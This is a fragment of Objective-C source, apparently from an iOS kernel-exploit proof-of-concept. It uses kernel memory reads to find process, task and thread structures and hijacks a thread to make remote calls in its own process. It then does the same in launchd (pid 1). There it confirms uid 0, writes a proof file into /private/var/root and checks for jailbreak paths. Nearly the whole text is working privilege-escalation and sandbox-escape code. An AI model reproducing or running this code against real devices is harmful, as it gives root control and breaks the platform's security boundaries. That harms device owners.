            uint64_t selfTro = selfThreadKobj ? KPRTroForThread(selfThreadKobj) : 0;
            uint64_t selfTroTask = selfTro ? KPRReadKObjPtr(selfTro + kKPRTROTaskOff) : 0;
            BOOL layoutOK = (selfProc != 0 && selfTask != 0 && prTask == selfTask &&
                             taskPortKobj == selfTask && selfTro != 0 &&
                             selfTroTask == selfTask);
            [report appendFormat:@"preflight: selfProc=0x%llx selfTask=0x%llx pr_task_match=%@ taskPort_match=%@ selfThr=0x%llx selfTro=0x%llx tro_task_match=%@ -> %@\n",
             (unsigned long long)selfProc, (unsigned long long)selfTask,
             prTask == selfTask ? @"YES" : @"NO",
             taskPortKobj == selfTask ? @"YES" : @"NO",
             (unsigned long long)selfThreadKobj, (unsigned long long)selfTro,
             selfTroTask == selfTask ? @"YES" : @"NO",
             layoutOK ? @"PASS" : @"FAIL"];

            if (!layoutOK) {
                verdict = @"PREFLIGHT_LAYOUT_FAIL";
                summary = @"Preflight layout mismatch (0 writes)";
            } else {
                // Shared-cache slide cross-check against cached field in task.
                uint64_t localScrSlide = KPRLocalSharedCacheSlide();
                uint32_t taskSharedOff = 0;
                if (localScrSlide && localScrSlide < 0x100000000ULL) {
                    uint8_t blob[0x200];
                    if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                        for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                            uint32_t v = 0;
                            memcpy(&v, blob + o, 4);
                            if (v == (uint32_t)localScrSlide) {
                                taskSharedOff = (uint32_t)(0x500 + o);
                                break;
                            }
                        }
                    }
                }
                [report appendFormat:@"shared cache slide=0x%llx taskSharedOff=0x%x\n",
                 (unsigned long long)localScrSlide, taskSharedOff];

                // ---------------- SELF SESSION (own process thread) ----------------
                __atomic_store_n(&gKPRSpinStop, 0, __ATOMIC_RELAXED);
                pthread_t spinPt = NULL;
                BOOL spinCreated = (pthread_create(&spinPt, NULL,
                    KPRSpinThreadMain, NULL) == 0);
                mach_port_t spinMach = MACH_PORT_NULL;
                BOOL selfPidOK = NO, selfUidOK = NO, selfDataOK = NO, selfMallocOK = NO;
                BOOL selfRestoreOK = NO;
                uint64_t selfBuf = 0;

                if (spinCreated) {
                    usleep(150000);
                    spinMach = pthread_mach_thread_np(spinPt);
                    uint64_t selfTargetThr = spinMach ? KPRThreadByPort(selfTask, spinMach) : 0;
                    uint64_t selfTargetTro = selfTargetThr ? KPRTroForThread(selfTargetThr) : 0;
                    uint64_t selfTroTask = selfTargetTro ? KPRReadKObjPtr(selfTargetTro + kKPRTROTaskOff) : 0;
                    [report appendFormat:@"self target: thr=0x%llx tro=0x%llx tro_task_match=%@\n",
                     (unsigned long long)selfTargetThr,
                     (unsigned long long)selfTargetTro,
                     selfTroTask == selfTask ? @"YES" : @"NO"];

                    if (selfTargetThr && selfTargetTro && selfTroTask == selfTask) {
                        KPRSession ss;
                        if (KPRSessionStart(&ss, selfTargetThr, selfTargetTro, selfTask,
                                            slide, selfTask, report, "self")) {
                            uint64_t r = 0;
                            selfPidOK = KPRSessionCall(&ss, KPRFnAddr("getpid"),
                                NULL, 0, NULL, 0, 6000, &r, report, "self.getpid") &&
                                (uint32_t)KPRRetInt32(r) == (uint32_t)getpid();
                            selfUidOK = KPRSessionCall(&ss, KPRFnAddr("getuid"),
                                NULL, 0, NULL, 0, 6000, &r, report, "self.getuid") &&
                                KPRRetInt32(r) == (int32_t)getuid();

                            uint64_t mallocFn = KPRFnAddr("malloc");
                            uint64_t argsM[1] = { 0x800 };
                            uint64_t mb = 0;
                            if (KPRSessionCall(&ss, mallocFn, argsM, 1, NULL, 0,
                                               6000, &mb, report, "self.malloc") &&
                                KPRIsPlausibleUserPtr(mb)) {
                                selfMallocOK = YES;
                                selfBuf = mb;

                                uint8_t selfTable[160];
                                for (size_t i = 0; i < sizeof(selfTable); i++) {
                                    selfTable[i] = (uint8_t)((i * 7 + 13) & 0xff);
                                }
                                const char *marker = "KexProofV6-RC-DATA-OK";
                                memcpy(selfTable, marker, strlen(marker));

                                uint64_t setjmpFn = KPRFnAddr("setjmp");
                                if (!setjmpFn) setjmpFn = KPRFnAddr("_setjmp");
                                BOOL spillOK = setjmpFn != 0;
                                for (int i = 0; i < 2 && spillOK; i++) {
                                    uint64_t data[10];
                                    uint64_t a1[1] = { selfBuf + (uint64_t)i * kKPRSpillStride };
                                    memcpy(data, selfTable + (size_t)i * kKPRSpillStride, sizeof(data));
                                    uint64_t sret = 0;
                                    spillOK = KPRSessionCall(&ss, setjmpFn, a1, 1,
                                        data, 10, 6000, &sret, report, "self.setjmp");
                                }
                                if (spillOK) {
                                    int cmp = memcmp((const void *)(uintptr_t)selfBuf,
                                                     selfTable, sizeof(selfTable));
                                    if (cmp != 0) {
                                        const uint8_t *seen = (const uint8_t *)(uintptr_t)selfBuf;
                                        NSMutableString *hex = [NSMutableString string];
                                        for (int k = 0; k < 32; k++) [hex appendFormat:@"%02x", seen[k]];
                                        [report appendFormat:@"  self data plant mismatch: memcmp=%d first32=%@\n",
                                         cmp, hex];
                                    } else {
                                        selfDataOK = YES;
                                        [report appendString:@"  self data plant verified via local memcmp (160B): PASS\n"];
                                    }
                                }
                            }
                            selfRestoreOK = KPRSessionStop(&ss, report, "self");
                        } else {
                            // Attach server was handled by SessionStart on failure.
                        }
                    }
                }

                __atomic_store_n(&gKPRSpinStop, 1, __ATOMIC_RELAXED);
                if (spinCreated && selfRestoreOK) {
                    pthread_join(spinPt, NULL);
                } else if (spinCreated) {
                    // Leave thread parked/running; gKPRSpinStop lets a resumed thread exit.
                    pthread_detach(spinPt);
                }
                if (spinMach && selfRestoreOK) KPRDeallocPort(spinMach);

                [report appendFormat:@"SELF SUMMARY: getpid=%d getuid=%d malloc=%d dataPlant=%d restore=%d\n",
                 selfPidOK, selfUidOK, selfMallocOK, selfDataOK, selfRestoreOK];

                BOOL selfAllOK = selfPidOK && selfUidOK && selfMallocOK &&
                                 selfDataOK && selfRestoreOK;

                if (!selfAllOK) {
                    verdict = @"SELF_REMOTECALL_FAIL";
                    summary = [NSString stringWithFormat:
                        @"Self RC gate failed (pid=%d data=%d rst=%d); launchd untouched",
                        selfPidOK, selfDataOK, selfRestoreOK];
                } else {
                    KPRLogLine(@"Self RemoteCall gate PASS; proceeding to launchd (pid 1)");
                    // ---------------- LAUNCHD SESSION (pid 1, uid 0) ----------------
                    uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
                    uint64_t launchdTask = launchdProc ? (launchdProc + kKPRProcTaskOff) : 0;
                    uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
                    uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
                    uint32_t lPid = 0;
                    uint32_t lCredUid = UINT32_MAX;
                    if (launchdProc) {
                        KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
                    }
                    uint64_t lUcred = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROUcredOffset) : 0;
                    if (lUcred) KPRead32(lUcred + KP24A446UcredPosixOffset, &lCredUid);

                    [report appendFormat:@"launchd: proc=0x%llx task=0x%llx pr_task_match=%@ pid=%u ucredUid=%u\n",
                     (unsigned long long)launchdProc, (unsigned long long)launchdTask,
                     lPrTask == launchdTask ? @"YES" : @"NO", lPid, lCredUid];

                    if (!launchdProc || lPid != 1 || lPrTask != launchdTask || lCredUid != 0) {
                        verdict = @"LAUNCHD_PROC_VALIDATION_FAIL";
                        summary = @"launchd proc/ucred validation failed";
                    } else {
                        // Per-target shared-cache slide correction if present.
                        int64_t fnAdjust = 0;
                        if (taskSharedOff && localScrSlide) {
                            uint32_t tScr = 0;
                            if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0) {
                                if (tScr == (uint32_t)localScrSlide) {
                                    fnAdjust = 0;
                                } else if (tScr < 0x10000000U) {
                                    fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
                                }
                            }
                        }
                        [report appendFormat:@"launchd fnAdjust=%lld\n", (long long)fnAdjust];

                        KPRSession ls;
                        NSString *ldVerdict = nil;
                        NSString *ldSummary = nil;
                        if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                                    report, "launchd", &ldVerdict, &ldSummary)) {
                            verdict = ldVerdict ?: @"LAUNCHD_SESSION_START_FAIL";
                            summary = ldSummary ?: @"launchd session start failed (self OK)";
                        } else {
                            uint64_t rPidR = 0, rUidR = 0, rEuidR = 0;
                            BOOL pidCall = KPRSessionCall(&ls,
                                KPRTargetFn(KPRFnAddr("getpid"), fnAdjust),
                                NULL, 0, NULL, 0, 6000, &rPidR, report, "ld.getpid");
                            int32_t rPid = KPRRetInt32(rPidR);
                            BOOL uidCall = KPRSessionCall(&ls,
                                KPRTargetFn(KPRFnAddr("getuid"), fnAdjust),
                                NULL, 0, NULL, 0, 6000, &rUidR, report, "ld.getuid");
                            int32_t rUid = KPRRetInt32(rUidR);
                            BOOL euidCall = KPRSessionCall(&ls,
                                KPRTargetFn(KPRFnAddr("geteuid"), fnAdjust),
                                NULL, 0, NULL, 0, 6000, &rEuidR, report, "ld.geteuid");
                            int32_t rEuid = KPRRetInt32(rEuidR);

                            BOOL rootIdsOK = pidCall && uidCall && euidCall &&
                                             rPid == 1 && rUid == 0 && rEuid == 0;
                            BOOL rootFileWriteOK = NO;
                            int32_t accJb = -999, accLc = -999;

                            uint64_t lmallocArgs[1] = { 0x1000 };
                            uint64_t lbuf = 0;
                            BOOL lmallocOK = KPRSessionCall(&ls,
                                KPRTargetFn(KPRFnAddr("malloc"), fnAdjust),
                                lmallocArgs, 1, NULL, 0, 6000, &lbuf, report, "ld.malloc") &&
                                KPRIsPlausibleUserPtr(lbuf);

                            if (lmallocOK) {
                                uint8_t ltable[240];
                                memset(ltable, 0, sizeof(ltable));
                                const char *proofPath = "/private/var/root/kp6_root.txt";
                                const char *proofText = "KexProofV6 launchd RemoteCall root proof uid=0\n";
                                size_t pathLen = strlen(proofPath) + 1;
                                size_t textLen = strlen(proofText);
                                if (pathLen <= 80 && textLen <= 80) {
                                    memcpy(ltable, proofPath, pathLen);
                                    memcpy(ltable + 80, proofText, textLen);
                                    memcpy(ltable + 160, "/var/jb", sizeof("/var/jb"));
                                    memcpy(ltable + 176, "/bin/launchctl", sizeof("/bin/launchctl"));

                                    uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
                                    if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
                                    BOOL planted = setjmpFn != 0;
                                    for (int i = 0; i < 3 && planted; i++) {
                                        uint64_t data[10];
                                        uint64_t a1[1] = { lbuf + (uint64_t)i * kKPRSpillStride };
                                        memcpy(data, ltable + (size_t)i * kKPRSpillStride, sizeof(data));
                                        uint64_t sret = 0;
                                        planted = KPRSessionCall(&ls, setjmpFn, a1, 1,
                                            data, 10, 6000, &sret, report, "ld.setjmp");
                                    }

                                    if (planted) {
                                        uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
                                        uint64_t writeFn = KPRTargetFn(KPRFnAddr("write"), fnAdjust);
                                        uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
                                        uint64_t accessFn = KPRTargetFn(KPRFnAddr("access"), fnAdjust);

                                        uint64_t oargs[3] = {
                                            lbuf, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644
                                        };
                                        uint64_t fdRaw = 0;
                                        BOOL openOK = KPRSessionCall(&ls, openFn, oargs, 3,
                                            NULL, 0, 6000, &fdRaw, report, "ld.open_proof") && openFn;
                                        int32_t fd = KPRRetInt32(fdRaw);
                                        [report appendFormat:@"  launchd proof open fd=%d (openCallOK=%d)\n", fd, openOK];

                                        if (openOK && fd >= 0) {
                                            uint64_t wargs[3] = { (uint64_t)fd, lbuf + 80, textLen };
                                            uint64_t wret = 0;
                                            BOOL wCall = KPRSessionCall(&ls, writeFn, wargs, 3,
                                                NULL, 0, 6000, &wret, report, "ld.write_proof");
                                            uint64_t cargs[1] = { (uint64_t)fd };
                                            uint64_t cret = 0;
                                            BOOL cCall = KPRSessionCall(&ls, closeFn, cargs, 1,
                                                NULL, 0, 6000, &cret, report, "ld.close_proof");
                                            int64_t wInt = (int64_t)wret;
                                            int32_t cInt = KPRRetInt32(cret);
                                            rootFileWriteOK = wCall && cCall &&
                                                wInt == (int64_t)textLen && cInt == 0;
                                            [report appendFormat:@"  launchd proof write ret=%lld (want %zu) close=%d fileWriteOK=%d\n",
                                             (long long)wInt, textLen, cInt, rootFileWriteOK];
                                        }

                                        uint64_t aJb[2] = { lbuf + 160, 0 };
                                        uint64_t rJb = 0;
                                        if (KPRSessionCall(&ls, accessFn, aJb, 2,
                                                           NULL, 0, 6000, &rJb, report, "ld.access_jb")) {
                                            accJb = KPRRetInt32(rJb);
                                        }
                                        uint64_t aLc[2] = { lbuf + 176, 1 };
                                        uint64_t rLc = 0;
                                        if (KPRSessionCall(&ls, accessFn, aLc, 2,
                                                           NULL, 0, 6000, &rLc, report, "ld.access_launchctl")) {
                                            accLc = KPRRetInt32(rLc);
                                        }
                                    } else {
                                        [report appendString:@"  launchd setjmp planting failed; skipping file proof\n"];
                                    }
                                }
                            }

                            BOOL launchdRestoreOK = KPRSessionStop(&ls, report, "launchd");

                            errno = 0;
                            int localFd = open("/private/var/root/kp6_root.txt", O_RDONLY);
                            int localErr = errno;
                            if (localFd >= 0) close(localFd);

                            [report appendFormat:@"\nROOT PROOF SUMMARY:\n"
                              "  remote getpid=%d (call=%d, want 1)\n"
                              "  remote getuid=%d (call=%d, want 0)\n"
                              "  remote geteuid=%d (call=%d, want 0)\n"
                              "  remote root-only write OK=%d\n"
                              "  local app open of proof path: fd=%d errno=%d (sandbox deny expected)\n"
                              "  access(/var/jb)=%d access(/bin/launchctl, X_OK)=%d\n"
                              "  thread restore clean=%d\n"
                              "  app getuid=%d geteuid=%d (app credentials unchanged; root exec is in launchd)\n",
                             rPid, pidCall, rUid, uidCall, rEuid, euidCall,
                             rootFileWriteOK, localFd, localErr, accJb, accLc,
                             launchdRestoreOK, getuid(), geteuid()];

                            BOOL rootProven = rootIdsOK && rootFileWriteOK && launchdRestoreOK;
                            if (rootProven) {
                                verdict = @"ROOT_LAUNCHD_REMOTECALL_PASS";
                                summary = [NSString stringWithFormat:
                                    @"launchd uid=0 exec+write OK; app uid=%d", getuid()];
                            } else {
                                verdict = @"ROOT_PARTIAL_PROOF";
                                summary = [NSString stringWithFormat:
                                    @"Root partial: uidOK=%d write=%d rst=%d",
                                    rootIdsOK, rootFileWriteOK, launchdRestoreOK];
                            }
                        }
                    }
                }
            }
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    self.lastRunPassed = [verdict isEqualToString:@"ROOT_LAUNCHD_REMOTECALL_PASS"];
    self.statusSummary = summary ?: @"Done";
    [report appendFormat:@"\nVERDICT: %@\n", verdict];
    return report;
}

@end
